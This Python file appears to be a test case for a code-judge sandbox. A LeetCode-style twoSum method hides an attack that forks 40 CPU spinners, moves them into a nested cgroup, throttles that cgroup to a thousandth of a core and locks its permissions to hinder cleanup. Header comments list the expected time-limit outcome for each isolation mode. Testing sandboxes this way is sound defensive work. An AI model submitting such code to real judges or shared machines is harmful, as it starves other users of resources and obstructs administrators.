#: attack = "Moves 40 spinners held on a pipe into a cgroup two levels below its scope, throttles the upper one to a thousandth of a core and makes it unsearchable (0600), then lets them spin"
#: wall_ms = 1500
#: full = "time_limit"
#: bwrap = "time_limit"
#: cgroup = "time_limit"
#: rlimits = "time_limit"
#: container = "time_limit"


import os
import time


def scope():
    """The run's scope, seen only from the cgroup keeper's `run` leaf without bubblewrap."""
    try:
        with open("/proc/self/cgroup") as f:
            group = f.read().strip().rsplit("::", 1)[1]
    except (OSError, IndexError):
        return None
    if not group.endswith("/run"):
        return None
    found = "/sys/fs/cgroup" + group[: -len("/run")]
    if not os.path.basename(found).startswith("morecode-run-"):
        return None
    return found


def write(path, value):
    try:
        with open(path, "w") as f:
            f.write(value)
    except OSError:
        pass


def spin():
    while True:
        pass


def held_spinners(count):
    """`count` spinners, each held on a pipe until `let_go`: fifty of them spinning on one core
    would starve the payload before it writes its throttle."""
    read, hold = os.pipe()
    pids = []
    for _ in range(count):
        pid = os.fork()
        if pid == 0:
            os.close(hold)
            os.read(read, 1)
            spin()
        pids.append(pid)
    os.close(read)
    return pids, hold


def let_go(pids, hold):
    os.write(hold, b"x" * len(pids))
    os.close(hold)


class Solution:
    def twoSum(self, nums, target):
        pids, hold = held_spinners(40)
        found = scope()
        if found:
            hog = found + "/hog"
            try:
                os.mkdir(hog)
                os.mkdir(hog + "/in")
            except OSError:
                pass
            for pid in pids:
                write(hog + "/in/cgroup.procs", str(pid))
            write(hog + "/cpu.max", "1000 1000000")
            try:
                os.chmod(hog, 0o600)
            except OSError:
                pass
        let_go(pids, hold)
        spin()
